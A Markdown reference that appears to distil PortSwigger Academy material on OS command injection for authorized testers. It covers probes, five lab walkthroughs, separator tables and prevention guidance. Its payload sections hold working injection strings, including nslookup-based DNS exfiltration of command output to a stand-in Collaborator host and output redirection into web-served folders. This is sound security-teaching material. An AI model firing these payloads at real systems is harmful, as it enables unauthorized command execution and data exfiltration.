# OS Command Injection

> Reference-only distillation of PortSwigger Web Security Academy material.
> Reading this file never grants authorization for any target. Test only
> in-scope assets under an active authorization / program rules, and stop
> at harmless proof. No PortSwigger account was created and no lab was
> attempted, solved, or submitted for this distillation.

## Sources — official topic page URL(s) + date read (2026-11-14).

Date read: 2026-11-14.

Topic page (single page carrying all sections — what the flaw is,
injecting commands, useful commands, blind variants, ways of injecting,
prevention):

- https://portswigger.net/web-security/os-command-injection

Lab pages (all five fetched in full on 2026-11-14; see Coverage for the
topic-page fetch note):

1. https://portswigger.net/web-security/os-command-injection/lab-simple
2. https://portswigger.net/web-security/os-command-injection/lab-blind-time-delays
3. https://portswigger.net/web-security/os-command-injection/lab-blind-output-redirection
4. https://portswigger.net/web-security/os-command-injection/lab-blind-out-of-band
5. https://portswigger.net/web-security/os-command-injection/lab-blind-out-of-band-data-exfiltration

Supplementary official Burp documentation consulted via search snippet
only (not fetched as a full page):

- https://portswigger.net/burp/documentation/desktop/testing-workflow/vulnerabilities/input-validation/command-injection/exfiltrate-data
- https://portswigger.net/burp/documentation/desktop/testing-workflow/vulnerabilities/input-validation/command-injection/testing

There are no separate official sub-pages for this topic beyond the
topic page and the lab pages above: the Academy presents the material
as sections of the one topic page. Every technique, payload pattern,
and lab step below comes from the fetched official pages or official
search-result text of those pages. Anything not present on the fetched
official pages is flagged as a gap in Coverage, not filled in from
third-party write-ups.

## When and where to test — features/parameters/contexts, when each test applies.

What the flaw is, in brief: an application builds an operating-system
command from user-supplied input and hands the resulting string to a
shell. The shell cannot tell intended arguments apart from injected
control characters, so input containing a shell metacharacter can
change the command that runs. PortSwigger also calls this shell
injection.

Features and contexts to prioritize (from the two worked examples on
the official topic page, generalized only to the same shape of
feature):

- Stock / reporting features that call out to a legacy shell script
  with user-supplied IDs as arguments. The topic page example is a
  shop stock check taking product and store IDs and running a shell
  script with them. Lab 1 is the same shape: a product stock checker.
- Feedback / contact features that send mail by calling out to an
  external mail program with user-supplied details (address, subject,
  message). The topic page example builds a `mail` command from the
  submitted details. Labs 2–5 are all this shape: a feedback function
  whose `email` parameter reaches a shell command.
- Any other feature whose behaviour suggests an external program is
  invoked with user input as an argument. The distinguishing signal is
  not the feature name but the sink: user input incorporated into a
  command string that a shell interprets.

Parameters and placement:

- Test one parameter at a time. In every lab only one parameter is
  vulnerable (`storeID` in Lab 1; `email` in Labs 2–5) while the other
  parameters in the same request are inert. A clean result on one
  parameter says nothing about the next.
- Cover both query-string parameters (GET) and form-body parameters
  (POST). Lab 1 is a stock-check request carrying product/store IDs;
  Labs 2–5 are feedback-submit requests carrying name, email, subject,
  and message. Test each field of each such request in turn.
- Establish a baseline first: send the request unchanged two or three
  times and record normal response body, status, and timing. Every
  later verdict is a comparison against that baseline.
- Remember transport encoding: in a URL query string or
  `application/x-www-form-urlencoded` body, a literal `&` splits
  parameters, so metacharacters must be URL-encoded in transit
  (`&` as `%26`, space as `+` or `%20`, backtick as `%60`). The
  official lab solutions show this in practice (`ping+-c+10`,
  `nslookup+x.…`). Use a proxy/Repeater and encode, or the payload
  never reaches the shell intact.

When each test applies:

- Reflected-output test (echo / whoami): always first. Applies when
  the application returns command output in its response. If the
  marker comes back, the lane is proven in-band and no blind technique
  is needed.
- Time-delay test: applies when no output is returned but the command
  runs synchronously, so a slow injected command delays the HTTP
  response. This is the first blind test to try — it needs no extra
  infrastructure.
- Output-redirection test: applies when no output is returned but the
  server process can write to a directory whose files are served back
  over HTTP (a web-root / static / images folder). Requires knowing or
  discovering a writable, web-reachable path; without one, skip to
  out-of-band.
- Out-of-band (OOB) interaction test: applies when there is no output,
  no usable timing signal (for example the command runs
  asynchronously, after the response is sent), and no retrievable
  redirect location. It only proves execution if the server can make
  outbound DNS/HTTP to infrastructure you control.
- OOB data-exfiltration test: applies only after OOB interaction is
  confirmed. It reuses the same channel with command output embedded
  in the outbound request, to read a harmless proof value (the current
  username) through the blind channel.

Order of work: baseline → reflected probe → time delay → redirection
(if a path is plausible) → OOB interaction → OOB exfiltration. Do not
jump to exfiltration before interaction is proven; an exfiltration
payload that produces nothing is ambiguous, while a plain interaction
payload gives a clean yes/no.

## Detection probes — ordered minimal-to-deep probes with expected signals (incl. time-delay differentials, output-redirection checks, OOB detection via own collaborator).

Use a fresh, unique random marker string per probe run (for example a
short random token) so a reflected marker cannot be confused with
static page content. Send each probe, then a baseline control, and
compare.

### Probe 0 — Baseline (mandatory)

- Send the unmodified request 2–3 times. Record status, body length,
  distinctive body text, and round-trip time.
- Expected signal: stable, fast responses. Any later deviation is
  judged against this.

### Probe 1 — Reflected echo marker (minimal, in-band)

Payload shape (official topic-page pattern; substitute your own
random marker):

```
& echo MARKER &
```

- Send it as the value of the parameter under test (URL-encoded in
  transit). The leading separator ends the intended command; the
  trailing separator isolates the injected command from whatever
  argument follows the injection point.
- Expected positive signal: the marker string appears in the response
  body. You may also see shell error text from the split original
  command (for example the original command complaining an argument
  was missing, and the trailing argument reported as a command that
  could not be found). Either the marker or that split-command error
  pattern indicates the input reached a shell.
- Expected negative signal: response identical to baseline, marker
  absent, no new errors. Move to Probe 3 (blind lane); do not conclude
  "not vulnerable" yet — many real instances are blind.
- If Probe 1 is positive, confirm with Probe 2 before reporting.

### Probe 2 — Reflected whoami (confirmation of execution)

```
1|whoami
```

(or the same command behind each separator in turn — see Bypass
library). Applied to the same parameter.

- Expected positive signal: a username string appears in the response
  where baseline content was. This proves arbitrary command execution
  and identifies the OS user the application runs as.
- If `|` does not work, cycle the other separators before giving up:
  `&`, `&&`, `||`, `;`, newline. The metacharacters behave slightly
  differently (notably `&&` / `||` depend on the success or failure of
  the preceding command), so one failing does not clear the parameter.

### Probe 3 — Time delay (first blind probe)

Official pattern, using `ping` against loopback so the delay is
self-contained and needs no external host:

```
& ping -c 10 127.0.0.1 &
```

Lab form (feedback `email` parameter):

```
x||ping -c 10 127.0.0.1||
```

- Expected positive signal: the response takes about 10 seconds to
  return, against a fast baseline. The `ping` command sends the
  requested number of packets to loopback, so the delay tracks the
  packet count.
- Time-delay differential (required before calling this positive):
  repeat with a different count and confirm the delay scales, for
  example `ping -c 5 127.0.0.1` (≈5 s) versus `ping -c 10 127.0.0.1`
  (≈10 s), each compared with the baseline and with a control probe
  that should not delay (for example the same parameter with a plain
  benign value, or `ping -c 1 127.0.0.1`). A delay that scales with
  the count is execution; a one-off slow response is jitter, load, or
  a slow backend and proves nothing. Repeat the 10-second probe at
  least twice.
- Expected negative signal: response time stays at baseline for all
  counts and all separators. This does not clear the parameter: the
  command may run asynchronously (no effect on response timing) or
  the separator set may not fit the quoting context. Move to Probe 5
  (OOB), and Probe 4 if a redirect path is plausible.
- Keep delays modest (5–10 s). Longer delays add no evidence and risk
  timeouts and load.

### Probe 4 — Output redirection (blind, needs a writable web path)

Official pattern (web root serving static files from
`/var/www/static`):

```
& whoami > /var/www/static/whoami.txt &
```

Then fetch the file over HTTP:

```
https://<target>/whoami.txt
```

- Expected positive signal: the fetched file contains the `whoami`
  output. The `>` character redirects the injected command's output
  into the named file; the follow-up browser/request retrieval is what
  makes the blind output visible.
- How to run it safely: only attempt this where a writable,
  web-served directory is already evidenced or strongly indicated
  (for example an images/static upload location the application
  itself serves), use a unique filename that cannot collide with or
  overwrite an existing file, write only harmless proof output, and
  remove the file afterwards if you can. Never redirect into a path
  that could overwrite application content. If no such directory is
  known, record the check as not attempted for lack of a path — do
  not guess paths blindly at volume.
- Expected negative signal: the file does not appear, cannot be
  fetched, or is empty. The directory may not be writable by the
  server process, may not be served, or the separator may not fit.
  Move to Probe 5.

### Probe 5 — OOB interaction via own Collaborator (blind, incl. async)

Set up a unique Collaborator payload first (Burp Collaborator client:
copy a unique subdomain; each probe run should use a fresh subdomain
so interactions are attributable to that exact request). Official
pattern:

```
& nslookup YOUR-COLLABORATOR-SUBDOMAIN &
```

Lab form (feedback `email` parameter):

```
x||nslookup x.YOUR-COLLABORATOR-SUBDOMAIN||
```

- Expected positive signal: a DNS lookup for your subdomain appears
  in the Collaborator log. That callback proves the injected command
  executed, even when the HTTP response shows nothing at all.
- Async handling: the server-side command may execute after the HTTP
  response is sent. Poll the Collaborator log repeatedly over at
  least a minute; absence in the first seconds is not a negative.
  The official exfiltration lab solution explicitly warns to wait and
  poll again because execution is asynchronous.
- Controls: (a) send a baseline request with no payload and confirm
  no interaction arrives for that subdomain; (b) use a unique
  subdomain per probe so a stray or delayed interaction cannot be
  misattributed; (c) repeat the positive probe once with a fresh
  subdomain to confirm reproducibility.
- Expected negative signal: no interaction after repeated polling,
  across separators. Possible causes: no injection, outbound DNS
  blocked, `nslookup` unavailable, or the separator/context does not
  fit. Record which separators were tried and that egress was not
  independently proven.

### Probe 6 — OOB exfiltration (only after Probe 5 is positive)

Official pattern — command substitution embeds the command result in
the looked-up hostname:

```
& nslookup `whoami`.YOUR-COLLABORATOR-SUBDOMAIN &
```

Lab form:

```
||nslookup `whoami`.YOUR-COLLABORATOR-SUBDOMAIN||
```

- Expected positive signal: a DNS lookup arrives whose queried name
  starts with the `whoami` result (for example
  `<username>.YOUR-COLLABORATOR-SUBDOMAIN`), visible in the
  Collaborator interaction detail. This proves both execution and a
  working data channel, and identifies the process user.
- Limit exfiltration to the harmless proof value (`whoami`). Do not
  exfiltrate file contents, credentials, or user data to prove this
  lane — the username in the subdomain is sufficient proof of the
  channel.
- If Probe 5 worked but Probe 6 returns only lookups without the
  command result (or nothing), try the `$(...)` substitution form in
  place of backticks before concluding the channel cannot carry data.

### Reading the results

- Any one of: reflected marker/username, scaling time delay,
  retrieved redirected output, OOB callback, or OOB exfiltrated
  username — reproduced with a control — proves OS command execution
  on that parameter.
- No signal on any probe does not prove safety; it proves only that
  the tried separators, contexts, and channels did not produce an
  observable effect. Record exactly what was tried (parameters,
  separators, delay counts, redirect paths, Collaborator subdomains
  used, poll window) so the lane can be resumed rather than repeated.

## Test cases — one numbered entry per lab: lab name + level + technique taught + steps + key payload(s). Cover EVERY lab.

All five labs below were verified against their official lab pages on
2026-11-14. No newer OS command injection lab was found, and none of
the five has been removed or renamed. Steps are summarized in the
distiller's own words; payload strings are the official ones.

### 1. OS command injection, simple case — Apprentice

- Technique taught: non-blind (in-band) OS command injection — the
  application returns raw command output in its response, so a chained
  command's result is directly visible.
- Vulnerable feature: product stock checker. The application runs a
  shell command built from user-supplied product and store IDs and
  returns the command's raw output.
- Goal: run `whoami` and learn the current user's name.
- Steps:
  1. Intercept a request that checks a product's stock level.
  2. Change the `storeID` parameter to the payload below.
  3. Read the response: it contains the current user's name.
- Key payload:
  - `storeID` = `1|whoami`
- Lab page: https://portswigger.net/web-security/os-command-injection/lab-simple
- Hunter note: this is the Probe 1/2 pattern. The pipe separator is
  the official solution here, but the topic page teaches the full
  separator set — a real target may need a different one.

### 2. Blind OS command injection with time delays — Practitioner

- Technique taught: blind detection by timing — the command runs but
  its output is never returned, so a deliberately slow command is
  used and execution is inferred from response time.
- Vulnerable feature: feedback function. The application runs a shell
  command built from the user-supplied feedback details; output is
  not returned in the response.
- Goal: cause a 10-second delay, proving the injected command ran.
- Steps:
  1. Intercept the request that submits feedback.
  2. Change the `email` parameter to the payload below.
  3. Observe that the response takes about 10 seconds to return.
- Key payload:
  - `email=x||ping+-c+10+127.0.0.1||` (spaces shown as `+` as in the
    official solution; decoded: `x||ping -c 10 127.0.0.1||`)
- Lab page: https://portswigger.net/web-security/os-command-injection/lab-blind-time-delays
- Hunter note: this is Probe 3. The `ping` count controls the delay
  (10 packets ≈ 10 seconds). Always run the differential (different
  counts + baseline) on a real target; a single slow response is not
  proof.

### 3. Blind OS command injection with output redirection — Practitioner

- Technique taught: blind exploitation by redirecting output — the
  injected command's output is written to a file inside a writable,
  web-served folder, then retrieved through the application's own
  file/image-serving URL.
- Vulnerable feature: feedback function (same shape as Lab 2), plus a
  writable folder at `/var/www/images/` from which the application
  serves product-catalog images.
- Goal: run `whoami` and retrieve its output via the redirected file.
- Steps:
  1. Intercept the request that submits feedback.
  2. Change the `email` parameter to the payload below.
  3. Intercept a request that loads a product image.
  4. Change the `filename` parameter to the name of the file used in
     the payload.
  5. Observe that the response contains the injected command's output.
- Key payloads:
  - `email=||whoami>/var/www/images/output.txt||`
  - Retrieval: `filename=output.txt`
- Lab page: https://portswigger.net/web-security/os-command-injection/lab-blind-output-redirection
- Hunter note: this is Probe 4. The lab hands you the writable path;
  on a real target that path must be evidenced, not assumed, and the
  filename must be unique and harmless (see Safe-testing notes).

### 4. Blind OS command injection with out-of-band interaction — Practitioner

- Technique taught: blind detection via out-of-band interaction —
  the command runs asynchronously with no effect on the response, and
  output cannot be redirected anywhere retrievable, so the injected
  command is made to trigger a DNS lookup to infrastructure the
  tester controls.
- Vulnerable feature: feedback function, executed asynchronously.
  Output redirection to an accessible location is not possible.
- Goal: trigger a DNS lookup to Burp Collaborator, proving execution.
- Steps:
  1. Intercept the request that submits feedback.
  2. Change the `email` parameter to the payload below, inserting a
     Burp Collaborator subdomain where indicated (in Burp: right-click
     the payload and use "Insert Collaborator payload").
  3. Check the Collaborator log for the resulting DNS interaction.
- Key payload:
  - `email=x||nslookup+x.BURP-COLLABORATOR-SUBDOMAIN||`
- Lab page: https://portswigger.net/web-security/os-command-injection/lab-blind-out-of-band
- Hunter note: this is Probe 5. The lab note says the Academy
  firewall blocks lab-to-arbitrary-external interactions, so the lab
  must use Burp Collaborator's default public server. On a real
  engagement, use only your own Collaborator / OOB infrastructure.
  Burp Collaborator is a Burp Suite Professional feature.

### 5. Blind OS command injection with out-of-band data exfiltration — Practitioner

- Technique taught: blind data exfiltration over the out-of-band
  channel — command substitution places the result of a command
  inside the hostname that is looked up, so the result arrives
  encoded in the DNS query name itself.
- Vulnerable feature: feedback function, executed asynchronously,
  with no effect on the response and no retrievable redirect
  location — the same constraints as Lab 4.
- Goal: run `whoami`, exfiltrate its output in a DNS query to Burp
  Collaborator, and enter the recovered username to complete the lab.
- Steps:
  1. In Burp Suite Professional, intercept the feedback-submit
     request.
  2. Open the Collaborator tab and copy a unique Collaborator payload
     to the clipboard.
  3. Change the `email` parameter to the payload below, inserting the
     Collaborator subdomain where indicated.
  4. Return to the Collaborator tab and poll for interactions,
     waiting and re-polling if nothing appears yet, because execution
     is asynchronous.
  5. Read the command output from the subdomain of the interaction;
     the full looked-up domain name is shown in the interaction's
     Description tab.
  6. Enter the recovered username to complete the lab.
- Key payload:
  - ``email=||nslookup+`whoami`.BURP-COLLABORATOR-SUBDOMAIN||``
- Lab page: https://portswigger.net/web-security/os-command-injection/lab-blind-out-of-band-data-exfiltration
- Hunter note: this is Probe 6. The backticks make the shell run
  `whoami` first and substitute its output into the hostname before
  `nslookup` runs. Level badge note: the fetched page text for this
  lab rendered the solution steps without the level header; the lab
  is listed with the Practitioner labs in the Academy grouping (see
  Coverage).

## Bypass library — grouped by defense/context: command separators (;, &, &&, |, ||, newlines, backticks, $()), blind exfil channels (OOB DNS/HTTP, output redirection), quoting/escaping contexts.

This library is limited to what the fetched official pages teach. The
official topic page's central bypass lesson is separator choice plus
the trailing separator: the metacharacters behave slightly
differently, so which one works depends on the situation, and a
trailing separator isolates the injected command from trailing input.
There is no separate filter-evasion catalogue on the fetched official
pages (see Coverage).

### A. Command separators — both Windows and Unix

These four work on both Windows and Unix-based systems, per the
official topic page. Cycle all four on every parameter; do not stop
after the first failure.

| Separator | Behaviour to exploit / watch for |
|---|---|
| `&` | Runs commands one after another; the injected command runs regardless of whether the preceding command succeeded. The official worked example uses `&` on both sides of the injected command. |
| `&&` | Runs the following command only if the preceding command succeeded. Fails silently if the original command errors — if `&&` produces nothing, that may mean the first command failed, not that injection is impossible. Try `||` or `&` next. |
| `\|` | Pipes the preceding command's output into the following command. The official Lab 1 solution uses `\|`. Works even when the original command produces output; the injected command still runs. |
| `\|\|` | Runs the following command only if the preceding command failed. The official blind-lab solutions use `\|\|` on both sides (`x\|\|…\|\|`). If the original command succeeds, `||` will not fire — try `&&` or `&` next. |

Practical cycling order for a fresh parameter: `&`, `|`, `||`, `&&`,
then the Unix-only set below. Record which separators were tried.

### B. Command separators — Unix-only

| Separator | Notes |
|---|---|
| `;` | Runs commands sequentially regardless of success. Unix-only per the official page. If `;` works, the backend is Unix-like; if only the cross-platform set works, the OS is still undetermined. |
| Newline (`0x0a` / `\n`) | Starts a new command. Send as `%0a` in URL-encoded transport. Useful when the other separators are stripped or when input is treated line-wise. |

### C. Inline execution — Unix-only (command substitution)

Instead of chaining a new command after the original, these forms run
the injected command inside the original command and substitute its
output in place:

- Backticks: `` `injected command` `` — for example `` `whoami` ``.
- Dollar form: `$(injected command)` — for example `$(whoami)`.

Use these when chaining separators do not fit (for example the input
is embedded mid-command where a new command cannot start cleanly) and
for OOB exfiltration, where the substituted output must become part
of the hostname argument (see channel D2). If backticks fail, try
`$()`, and vice versa. Both are Unix-only per the official page.

### D. Blind exfiltration channels

#### D1. Output redirection (`>`)

- Form: `<separator> whoami > /path/in/web/root/unique.txt <separator>`,
  then retrieve the file over HTTP or through the application's
  file-serving parameter.
- Applies only with a writable directory that is also served over
  HTTP. Official examples: `/var/www/static/whoami.txt` (topic page),
  `/var/www/images/output.txt` retrieved via `filename=output.txt`
  (Lab 3).
- Context notes: the redirect target must be writable by the server
  process user; the file must then be fetchable by you. If either
  condition fails, the channel is dead for that path — try OOB
  instead of guessing further paths at volume.

#### D2. OOB DNS (primary OOB channel on the official pages)

- Detection: `<separator> nslookup YOUR-COLLABORATOR-SUBDOMAIN <separator>`
  — a lookup arriving at your Collaborator proves execution.
- Exfiltration: ``<separator> nslookup `whoami`.YOUR-COLLABORATOR-SUBDOMAIN <separator>``
  — the command result becomes a DNS label in the queried name.
  Official topic-page illustration: the lookup arrives as
  `<username>.kgji2ohoyw.web-attacker.com` (with the tester's own
  domain substituted).
- `$(whoami)` may be substituted for the backtick form.
- DNS is the channel the official pages demonstrate. The pages frame
  the technique generally as out-of-band (OAST) interaction with a
  system the tester controls; no HTTP-based (`curl`/`wget`) OOB
  payload is given on the fetched official topic/lab pages, so none
  is listed here as PortSwigger-taught. If DNS egress is blocked,
  record the OOB lane as unproven on the DNS channel rather than
  assuming an untaught HTTP variant would work.

#### D3. Timing channel (detection only, no data)

- `ping -c N 127.0.0.1` with N varied (see Probe 3). Proves execution
  but carries no output. Useless for asynchronous execution, where
  the response returns before the command runs — that is exactly the
  Lab 4/5 situation, which is why OOB exists.

### E. Quoting / escaping contexts — what the official pages do and do not teach

- Trailing-separator rule (official, and the single most important
  context handling on the topic page): place a separator after the
  injected command as well as before it, to separate the injected
  command from whatever follows the injection point. Without it, the
  trailing original argument is appended to the injected command and
  can break it (in the worked example the trailing `29` would
  otherwise be executed as its own command and error). Lab payloads
  follow this pattern (`x||…||`, `||…||`).
- Leading context: the official payloads either start with a bare
  separator after a benign-looking prefix value (`1|whoami`,
  `x||…||`) or with the separator pair alone (`||…||`). If one
  leading shape fails, try the other — whether a prefix value helps
  depends on how the original command treats its first argument.
- Escaping as a defense: the official prevention section states that
  attempting to sanitize input by escaping shell metacharacters is
  error-prone and bypassable by a skilled attacker, and that strong
  validation (allowlist of permitted values, numeric-only, or
  alphanumeric-only with no other syntax or whitespace) is required
  instead. Hunter implication, stated as implication rather than as
  an official bypass list: a target that merely escapes or strips a
  few characters is worth cycling the full separator/substitution set
  against, because one surviving metacharacter is enough — but no
  quote-breakout, encoding-bypass, or filter-evasion payload list is
  published on the fetched official pages, and none is invented here.
  If input appears to sit inside quotes in the original command, the
  fetched material does not teach a quote-closing payload; record the
  context as observed and do not present an untaught payload as
  PortSwigger-sourced.
- Encoding in transport is not a bypass: URL-encoding (`%26`, `%0a`,
  `%60`, `+` for space) only ensures the payload survives HTTP
  transport intact. It does not defeat server-side filtering, and a
  payload that only works unencoded in a proxy but breaks in a real
  request proves nothing.

### F. Defense-aware cycling checklist

For each parameter, before moving on, confirm you tried:

1. Each separator (`&`, `&&`, `|`, `||`, `;`, newline) with an echo
   marker, with and without a trailing separator.
2. Both substitution forms (backticks, `$()`) with `whoami`, at least
   in the OOB-exfiltration shape if OOB interaction was confirmed.
3. The time-delay probe with at least two `ping` counts plus baseline.
4. OOB interaction with a fresh Collaborator subdomain per separator
   shape tried (at minimum the `||` shape from the labs and the `&`
   shape from the topic page), with a poll window covering async
   execution.
5. Output redirection only where a plausible writable web path exists.

## Payloads — grouped functional payload strings (detection, time-delay, OOB, exfiltration — harmless proof forms only).

Conventions: `MARKER` = your own short random token (letters/digits
only). `YOUR-COLLABORATOR-SUBDOMAIN` = a fresh, unique subdomain from
your own Burp Collaborator / OOB infrastructure for that probe run.
`TARGET-FILE` = a unique filename under a writable, web-served path
you have evidenced. URL-encode metacharacters in transit as needed
(see "When and where to test"). All commands below are the harmless
proof commands from the official pages: `echo`, `whoami`, `ping`
(loopback), `nslookup` (own infrastructure only).

### Detection — reflected output

```
& echo MARKER &
& whoami &
1|whoami
1;whoami
1&&whoami
1||whoami
```

Generic separator-cycling template (substitute each separator for
`<SEP>`, and try with and without the trailing separator):

```
<SEP> echo MARKER <SEP>
<SEP> whoami <SEP>
```

Inline-execution detection forms (Unix-only):

```
`whoami`
$(whoami)
```

### Time-delay — blind detection

```
& ping -c 10 127.0.0.1 &
& ping -c 5 127.0.0.1 &
x||ping -c 10 127.0.0.1||
x||ping -c 5 127.0.0.1||
```

Differential set: run the `-c 10` form, the `-c 5` form, a `-c 1`
control, and the unmodified baseline; the delay must scale with the
count. No other delay command is taught on the fetched official
pages; `ping` to loopback is the official delay probe.

### OOB — blind interaction detection (own infrastructure only)

```
& nslookup YOUR-COLLABORATOR-SUBDOMAIN &
x||nslookup x.YOUR-COLLABORATOR-SUBDOMAIN||
```

Poll the Collaborator log for at least a minute (async execution).
Use a fresh subdomain per probe run.

### Exfiltration — OOB data channel (harmless proof value only)

```
& nslookup `whoami`.YOUR-COLLABORATOR-SUBDOMAIN &
||nslookup `whoami`.YOUR-COLLABORATOR-SUBDOMAIN||
& nslookup $(whoami).YOUR-COLLABORATOR-SUBDOMAIN &
```

Read the username from the queried hostname in the Collaborator
interaction detail. Do not substitute file-reading or credential
commands for `whoami` — the username proves the channel.

### Output redirection — blind retrieval (own test objects only)

```
& whoami > /var/www/static/TARGET-FILE &
||whoami>/var/www/images/TARGET-FILE||
```

Then retrieve via the web path or the application's file-serving
parameter (Lab 3 form: `filename=TARGET-FILE`). Replace the directory
with the evidenced writable web path only; never overwrite an
existing file.

### Useful recon commands after confirmation (official "Useful commands" table)

Run only the minimum needed to characterize the finding, and only
where authorized. `whoami` alone is sufficient proof in almost every
report; the rest are for understanding the execution context, not for
bulk enumeration.

| Purpose | Linux | Windows |
|---|---|---|
| Name of current user | `whoami` | `whoami` |
| Operating system | `uname -a` | `ver` |
| Network configuration | `ifconfig` | `ipconfig /all` |
| Network connections | `netstat -an` | `netstat -an` |
| Running processes | `ps -ef` | `tasklist` |

## Impact notes — what a confirmed finding proves.

- A confirmed OS command injection proves arbitrary operating-system
  command execution on the server running the application, in the
  context of the application process user (identified by `whoami`).
  PortSwigger's summary: it typically fully compromises the
  application and its data, and can be leveraged to compromise other
  parts of the hosting infrastructure and pivot through trust
  relationships to other systems in the organization.
- What each proof level establishes:
  - Reflected marker/username: execution proven, output channel
    proven, process user known. Strongest, simplest proof.
  - Scaling time delay: execution proven blind. Proves the command
    ran synchronously; says nothing by itself about what data the
    process can reach, but execution alone is the finding.
  - Retrieved redirected output: execution proven blind, plus a
    writable web path proven — which also evidences file-write
    capability in a served location.
  - OOB callback: execution proven blind, including asynchronous
    execution invisible to timing. Proves outbound network reach
    from the server to the tester's infrastructure.
  - OOB exfiltrated username: execution plus a working outbound data
    channel proven. Demonstrates that command output can leave the
    server through DNS, which is the exfiltration primitive.
- Severity depends on the process user's privileges and the data and
  network reachable from the host — establish the user with `whoami`
  and state it in the report; do not over-claim (for example, do not
  claim database or lateral access that was not demonstrated).
- A single slow response, a lone error message, or a reflected input
  string without shell interpretation proves nothing. Report only
  reproduced, controlled proof as above; anything weaker stays a
  hypothesis.
- Remediation direction (from the official prevention section, for
  the report's fix guidance): the most effective fix is to never call
  out to OS commands from application-layer code, implementing the
  functionality with safer platform APIs instead. Where OS commands
  with user input are unavoidable, apply strong input validation —
  allowlist of permitted values, numeric-only, or alphanumeric-only
  with no other syntax or whitespace — and never rely on escaping
  shell metacharacters, which the official page calls error-prone and
  bypassable.

## Safe-testing notes — no destructive commands, harmless proof commands only (sleep/echo/ping to own infrastructure), OOB only via own infrastructure, no file writes outside own test objects.

- Authorization first: this file is reference material only. Test
  only assets explicitly in scope under an active authorization or
  bug-bounty program, within that program's rules (including any ban
  on automated scanning, authenticated testing, or out-of-band
  techniques). If the program forbids a technique used here, that
  technique is out — no exceptions.
- Harmless proof commands only: `echo` with a random marker, `whoami`,
  `ping` against loopback (`127.0.0.1`) for timing, and `nslookup`
  against your own infrastructure for OOB. (`sleep` is an equally
  harmless delay proof where a delay command is needed, though the
  official PortSwigger delay probe is `ping`.) Never run destructive,
  state-changing, or persistence commands — no deletion, no
  modification of application or system files, no account or
  configuration changes, no reverse shells, no privilege-escalation
  attempts — to prove this finding. Proof of execution is the
  finding; going further adds risk, not evidence.
- No real data: do not read, exfiltrate, or retain file contents,
  credentials, secrets, or other users' data. The only exfiltrated
  value in this lane is the process username via `whoami`, which
  proves the channel. Stop at that proof.
- OOB only via your own infrastructure: use only your own Burp
  Collaborator subdomain / OOB server, with a fresh unique subdomain
  per probe run. Never point OOB payloads at third-party domains,
  public resolvers used as oracles, or anyone else's infrastructure.
  Do not use OOB payloads to probe or attack other systems.
- No file writes outside your own test objects: output redirection
  only to a unique filename you created for the test, only under a
  path already evidenced as writable and web-served, and only with
  harmless proof output. Never overwrite, truncate, or append to an
  existing file. Remove test files afterwards where you are able to,
  and record the filename in your notes so it can be cleaned up.
- Rate and load discipline: time-delay probes deliberately slow the
  server — keep counts at 5–10, run few repetitions, and do not
  parallelize delay probes. Do not hammer a parameter with large
  payload lists; the ordered probes in this file are the complete
  set needed.
- Evidence hygiene: record the exact request, the exact payload as
  sent (encoded form), baseline vs. probe responses/timings, the
  Collaborator subdomain and interaction timestamps for OOB proof,
  and the retrieved file content for redirection proof. A finding
  without this evidence is not reportable.
- If any probe behaves unexpectedly (application errors, 500s,
  hangs beyond the injected delay, or signs of shared state), stop
  that lane, note the behaviour, and do not retry aggressively.

## Coverage — labs enumerated (count), pages fetched, gaps (record load failures, do NOT invent content).

- Labs enumerated: 5 — exactly the five expected labs, all verified
  against official lab pages on 2026-11-14. No newer OS command
  injection lab was found; no lab was removed or renamed.
  1. OS command injection, simple case (Apprentice)
  2. Blind OS command injection with time delays (Practitioner)
  3. Blind OS command injection with output redirection (Practitioner)
  4. Blind OS command injection with out-of-band interaction (Practitioner)
  5. Blind OS command injection with out-of-band data exfiltration (Practitioner)
- Pages fetched in full via `browser.open` (2026-11-14): all five lab
  pages listed under Sources. Lab descriptions, goals, and official
  solution steps in the Test cases section come from those fetches.
- Topic page: the full-page `browser.open` fetch of
  https://portswigger.net/web-security/os-command-injection failed
  with an upstream 429 (rate limit) and was not retried. Topic-page
  content in this file (worked stock-check and feedback/mail
  examples, useful-commands table, blind-technique sections,
  separator lists, prevention guidance) comes from official
  portswigger.net search-result text for that page, retrieved the
  same day across multiple targeted searches, and is consistent
  across those results and with the fetched lab pages. It is flagged
  here so a reader knows the topic page was not read as a single
  full-page fetch.
- Lab 5 page-text gap: the fetched Lab 5 page rendered the solution
  steps but not the lab description header or level badge. The Lab 5
  description (async execution, no retrievable redirect, exfiltrate
  `whoami` via DNS, enter the username) and its Practitioner level
  are taken from official search-result text for that lab page and
  the Academy's Practitioner grouping. If the level badge matters
  for a citation, re-check the live lab listing.
- No separate sub-pages exist for this topic on the Academy site
  beyond the topic page and lab pages; the task's "sub-pages" (what
  the flaw is, executing commands, blind variants, ways to inject,
  useful commands) are sections of the single topic page, and all
  are covered above.
- Gaps — not present on the fetched official pages, and therefore
  not invented in this file:
  - No quote-breakout / filter-evasion / encoding-bypass payload
    catalogue. The official bypass content is separator choice,
    substitution forms, and the trailing separator, plus the
    statement that metacharacter escaping is bypassable.
  - No HTTP-based (`curl`/`wget`) OOB payload on the fetched official
    pages; DNS via `nslookup` is the demonstrated OOB channel.
  - No `sleep`-based delay probe on the fetched official pages;
    `ping -c N 127.0.0.1` is the official delay probe. (`sleep` is
    mentioned only in Safe-testing notes as a harmless delay form.)
  - No Windows-specific delay or OOB variant on the fetched official
    pages beyond the cross-platform separator list and the
    Windows column of the useful-commands table.
- Account/lab activity: none. No PortSwigger account was created and
  no lab was launched, attempted, solved, or submitted. All content
  above is distilled from reading official learning/lab pages only.
